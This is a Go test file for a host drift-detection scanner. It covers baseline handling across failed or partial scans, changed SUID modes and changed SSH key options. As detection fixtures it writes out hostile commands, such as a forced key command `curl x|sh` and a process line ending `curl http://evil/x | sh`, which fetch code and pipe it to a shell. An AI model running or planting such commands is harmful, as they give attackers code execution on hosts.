package scan

import (
	"context"
	"errors"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/checks"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func scanWith(t *testing.T, st *store.Store, m Meta, f collect.Facts, errs ...error) *Result {
	t.Helper()
	m.Target, m.StartedAt = "web", time.Now()
	res, err := Process(context.Background(), st, m, f, errs)
	if err != nil {
		t.Fatal(err)
	}
	return res
}

// accept marks everything on the host as normal, held items one by one as
// a person has to.
func accept(t *testing.T, st *store.Store) {
	t.Helper()
	ctx := context.Background()
	if _, err := AcceptLatest(ctx, st, "web"); err != nil {
		t.Fatal(err)
	}
	h, err := st.HostByTarget(ctx, "web")
	if err != nil {
		t.Fatal(err)
	}
	items, err := st.ReviewItems(ctx, h.ID)
	if err != nil {
		t.Fatal(err)
	}
	var ds []store.Decision
	for _, it := range items {
		ds = append(ds, store.Decision{Kind: it.Kind, Key: it.Key, Status: store.StatusAccepted})
	}
	if err := st.Decide(ctx, h.ID, ds); err != nil {
		t.Fatal(err)
	}
}

func fullFacts() collect.Facts {
	f := cleanFacts()
	f.Host.Root = true
	f.Files = []collect.WatchedFile{{Path: "/etc/profile", SHA256: "aa", Size: 3}}
	f.Modules = []collect.Module{{Name: "ext4"}}
	f.SUID = []collect.SUIDFile{{Path: "/usr/bin/sudo", Owner: "root", Mode: "4755"}}
	// An accepted detection (a preload entry).
	f.Files = append(f.Files, collect.WatchedFile{Path: checks.PreloadPath, SHA256: "bb", Size: 9, Lines: []string{"/usr/lib/x.so"}})
	return f
}

func allFailed() []error {
	var errs []error
	for _, n := range []string{"users", "processes", "sockets", "cron", "systemd", "authorized_keys", "files", "modules", "process_memory", "suid"} {
		errs = append(errs, errors.New(n+": context deadline exceeded"))
	}
	return errs
}

func active(r *Result) []string {
	var out []string
	for _, f := range r.Findings {
		if f.BaselineStatus != store.FindingBaselined {
			out = append(out, f.CheckID+" "+f.Title)
		}
	}
	return out
}

func TestFailedScanKeepsDecisions(t *testing.T) {
	st := openStore(t)
	scanWith(t, st, Meta{}, fullFacts())
	accept(t, st)
	before := scanWith(t, st, Meta{}, fullFacts()).Baseline

	bad := collect.Facts{Host: fullFacts().Host}
	r := scanWith(t, st, Meta{}, bad, allFailed()...)
	if r.Baseline != before || len(r.Removed) != 0 {
		t.Errorf("after a failed scan: %+v (was %+v), removed %v", r.Baseline, before, r.Removed)
	}
	r = scanWith(t, st, Meta{}, fullFacts())
	if r.Baseline != before || len(active(r)) != 0 {
		t.Errorf("same host again: %+v, active %v", r.Baseline, active(r))
	}
}

func TestSkippedStepsAndLostRootKeepItems(t *testing.T) {
	st := openStore(t)
	scanWith(t, st, Meta{}, fullFacts())
	accept(t, st)
	before := scanWith(t, st, Meta{}, fullFacts()).Baseline

	f := fullFacts()
	f.SUID = nil
	r := scanWith(t, st, Meta{}, f, errors.New("suid: skipped by your settings"), errors.New("process_memory: skipped by your settings"))
	if r.Baseline != before || len(r.Removed) != 0 {
		t.Errorf("steps off: %+v removed %v", r.Baseline, r.Removed)
	}

	// Without root: no keys, no owners of ports, fewer files, no errors.
	f = fullFacts()
	f.Host.Root = false
	f.Keys, f.Cron, f.SUID, f.Files = nil, nil, nil, nil
	f.Sockets[0].Procs = nil
	for i := 0; i < 2; i++ { // the second time the last scan had no root either
		r = scanWith(t, st, Meta{}, f)
		if r.Baseline != before || len(r.Removed) != 0 || len(active(r)) != 0 {
			t.Fatalf("no root %d: %+v removed %v active %v", i, r.Baseline, r.Removed, active(r))
		}
	}

	// A complete scan still removes what is gone.
	f = fullFacts()
	f.Keys = nil
	r = scanWith(t, st, Meta{}, f)
	if len(r.Removed) != 1 || r.Removed[0].Kind != baseline.KindSSHKey {
		t.Errorf("removed = %v", r.Removed)
	}
}

// A first list that was cut off must not make the rest look newly added, nor
// accept it without asking.
func TestAfterPartialListIsNotCalledNew(t *testing.T) {
	st := openStore(t)
	f := cleanFacts()
	scanWith(t, st, Meta{}, f, errors.New("cron: output truncated at the size limit"))
	accept(t, st)
	f.Cron = append(f.Cron, collect.CronEntry{Source: "/etc/cron.d/backup", User: "root", Schedule: "1 * * * *", Command: "/usr/local/bin/backup"})
	r := scanWith(t, st, Meta{}, f)
	got := ids(r.Findings)["S1"]
	if !strings.HasPrefix(got.Title, "Found after an incomplete look") || got.BaselineStatus != store.FindingSuspect || r.AutoAccepted != 0 {
		t.Errorf("finding = %+v, auto %d", got, r.AutoAccepted)
	}
	// After one complete read, additions are new again.
	f.Cron = append(f.Cron, collect.CronEntry{Source: "/etc/cron.d/x", User: "root", Schedule: "1 * * * *", Command: "/usr/local/bin/x"})
	r = scanWith(t, st, Meta{}, f)
	for _, x := range r.Findings {
		if x.CheckID == "S1" && strings.Contains(x.Title, "/etc/cron.d/x") && strings.HasPrefix(x.Title, "New ") {
			return
		}
	}
	t.Errorf("no new-job finding: %v", active(r))
}

func TestReviewAllLastsUntilDecided(t *testing.T) {
	st := openStore(t)
	scanWith(t, st, Meta{ReviewAll: true}, cleanFacts(), errors.New("modules: unreadable"))
	f := cleanFacts()
	f.Sockets = append(f.Sockets, collect.Socket{Proto: "tcp", State: "LISTEN", LocalAddr: "127.0.0.1", LocalPort: 8080})
	for i := 0; i < 2; i++ {
		if r := scanWith(t, st, Meta{}, f, errors.New("modules: unreadable")); r.AutoAccepted != 0 || r.Baseline.Accepted != 0 {
			t.Fatalf("ordinary scan %d accepted by itself: auto %d, %+v", i, r.AutoAccepted, r.Baseline)
		}
	}
	accept(t, st)
	// Everything is decided: a kind looked at for the first time is handled
	// as usual.
	f.Modules = []collect.Module{{Name: "ext4"}}
	if r := scanWith(t, st, Meta{}, f); r.AutoAccepted != 1 {
		t.Errorf("the hold outlived the decisions: auto %d", r.AutoAccepted)
	}
}

func TestChangedRightsAndKeyOptions(t *testing.T) {
	suid := func(path, mode string) func(*collect.Facts) {
		return func(f *collect.Facts) { f.SUID = []collect.SUIDFile{{Path: path, Owner: "root", Mode: mode}} }
	}
	opts := func(o ...string) func(*collect.Facts) {
		return func(f *collect.Facts) { f.Keys[0].Options = o }
	}
	limited := []string{"restrict", `command="/usr/bin/backup"`}
	for _, tc := range []struct {
		name, check string
		sev         checks.Severity // "" for no finding
		a, b        func(*collect.Facts)
	}{
		{"setgid to setuid", "A3", checks.High, suid("/usr/bin/ssh-agent", "2755"), suid("/usr/bin/ssh-agent", "4755")},
		{"setuid to setgid", "A3", checks.Medium, suid("/usr/bin/ssh-agent", "4755"), suid("/usr/bin/ssh-agent", "2755")},
		{"odd folder", "A3", checks.High, suid("/home/x/sh", "2755"), suid("/home/x/sh", "4755")},
		{"same rights", "A3", "", suid("/usr/bin/sudo", "4755"), suid("/usr/bin/sudo", "4755")},
		{"unread mode", "A3", "", suid("/usr/bin/sudo", "4755"), suid("/usr/bin/sudo", "")},
		{"options removed", "S3", checks.High, opts(limited...), opts()},
		{"command changed", "S3", checks.High, opts(limited...), opts("restrict", `command="/bin/sh"`)},
		{"forced command added", "S3", checks.High, opts(), opts(`command="curl x|sh"`)},
		{"pty allowed again", "S3", checks.High, opts("restrict"), opts("restrict", "pty")},
		{"only limits added", "S3", checks.Low, opts(), opts("restrict", `from="10.0.0.1"`)},
		{"reordered", "S3", "", opts(limited...), opts(limited[1], limited[0])},
		{"hostile long option", "S3", checks.High, opts(strings.Repeat("a", 5000) + "1"), opts(strings.Repeat("a", 5000) + "2")},
	} {
		t.Run(tc.name, func(t *testing.T) {
			st := openStore(t)
			f := cleanFacts()
			tc.a(&f)
			scanWith(t, st, Meta{}, f)
			accept(t, st)
			g := cleanFacts()
			tc.b(&g)
			r := scanWith(t, st, Meta{}, g)
			var got checks.Severity
			for _, x := range r.Findings {
				if x.CheckID == tc.check && x.BaselineStatus != store.FindingBaselined && strings.Contains(x.Title, "changed") {
					got = x.Severity
				}
			}
			if got != tc.sev {
				t.Errorf("severity = %q, want %q: %v", got, tc.sev, active(r))
			}
			if tc.sev.Rank() >= checks.High.Rank() {
				if again := scanWith(t, st, Meta{}, g); again.Baseline.Suspicious != 1 {
					t.Errorf("not held as suspicious: %+v", again.Baseline)
				}
			}
		})
	}
}

// Baselines from before key options were recorded must not report them all.
func TestKeyOptionsFirstRecordedIsNotAChange(t *testing.T) {
	old := baseline.Item{Kind: baseline.KindSSHKey, Data: map[string]string{"user": "a"}}
	f := cleanFacts()
	f.Keys[0].Options = []string{"restrict"}
	for _, it := range baseline.Derive(f, nil) {
		if it.Kind == baseline.KindSSHKey && baseline.Changed(old, it) {
			t.Error("first recording reported as a change")
		}
	}
}

func TestAcceptedDetectionThatGetsWorseReturns(t *testing.T) {
	st := openStore(t)
	facts := func(cmd string) collect.Facts {
		f := cleanFacts()
		f.Processes = append(f.Processes, collect.Process{PID: 50, PPID: 1, Comm: "node", Exe: "/usr/bin/node", Cmdline: "node"},
			collect.Process{PID: 51, PPID: 50, Comm: "sh", Exe: "/usr/bin/dash", Cmdline: cmd})
		return f
	}
	// The same key (first 100 characters), a worse command after it.
	ok := "sh -c /usr/bin/ffmpeg -i /srv/uploads/" + strings.Repeat("a", 80)
	scanWith(t, st, Meta{}, facts(ok))
	accept(t, st)
	r := scanWith(t, st, Meta{}, facts(ok+"; curl http://evil/x | sh"))
	got := ids(r.Findings)["P3"]
	if got.Severity != checks.High || got.BaselineStatus != store.FindingSuspect {
		t.Fatalf("finding = %s %s", got.Severity, got.BaselineStatus)
	}
	// Accepted at the higher rating, it stays accepted when it comes and goes.
	accept(t, st)
	for _, cmd := range []string{ok, ok + "; curl http://evil/x | sh"} {
		if got := ids(scanWith(t, st, Meta{}, facts(cmd)).Findings)["P3"]; got.BaselineStatus != store.FindingBaselined {
			t.Errorf("after accepting, %s %s", got.Severity, got.BaselineStatus)
		}
	}
}

func TestEveryCheckNamesItsCollectors(t *testing.T) {
	for _, c := range append(checks.All(), checks.Windows()...) {
		if len(findingNeeds[c.ID()]) == 0 {
			t.Errorf("check %s is missing from findingNeeds", c.ID())
		}
	}
}

// A held item that no drift check covers must not crash the scan or reword
// another finding.
func TestSuspiciousItemWithoutDriftCheck(t *testing.T) {
	for _, only := range []bool{true, false} {
		st := openStore(t)
		f := fullFacts() // holds a preload list
		scanWith(t, st, Meta{}, f)
		accept(t, st)
		h, err := st.HostByTarget(context.Background(), "web")
		if err != nil {
			t.Fatal(err)
		}
		if err := st.Decide(context.Background(), h.ID, []store.Decision{{Kind: baseline.KindFile, Key: checks.PreloadPath, Status: store.StatusSuspicious}}); err != nil {
			t.Fatal(err)
		}
		if !only {
			f.Cron = append(f.Cron, collect.CronEntry{Source: "/etc/cron.d/x", User: "root", Schedule: "1 * * * *", Command: "/usr/local/bin/x"})
		}
		for _, x := range scanWith(t, st, Meta{}, f).Findings {
			if strings.HasPrefix(x.Title, "Still present") {
				t.Errorf("relabelled: %s", x.Title)
			}
		}
	}
}

// A key read without the limits it had is raised whatever else failed, or
// whoever makes a step fail could loosen a key unseen.
func TestKeyLosesOptionsWhileAStepFails(t *testing.T) {
	for _, why := range []string{"suid: skipped by your settings", "authorized_keys: too big to read to the end"} {
		st := openStore(t)
		f := cleanFacts()
		f.Keys[0].Options = []string{"restrict"}
		scanWith(t, st, Meta{}, f)
		accept(t, st)
		r := scanWith(t, st, Meta{}, cleanFacts(), errors.New(why))
		if !slices.ContainsFunc(r.Findings, func(x checks.Finding) bool {
			return x.CheckID == "S3" && x.BaselineStatus != store.FindingBaselined
		}) {
			t.Errorf("%s: not raised: %v", why, active(r))
		}
	}
}
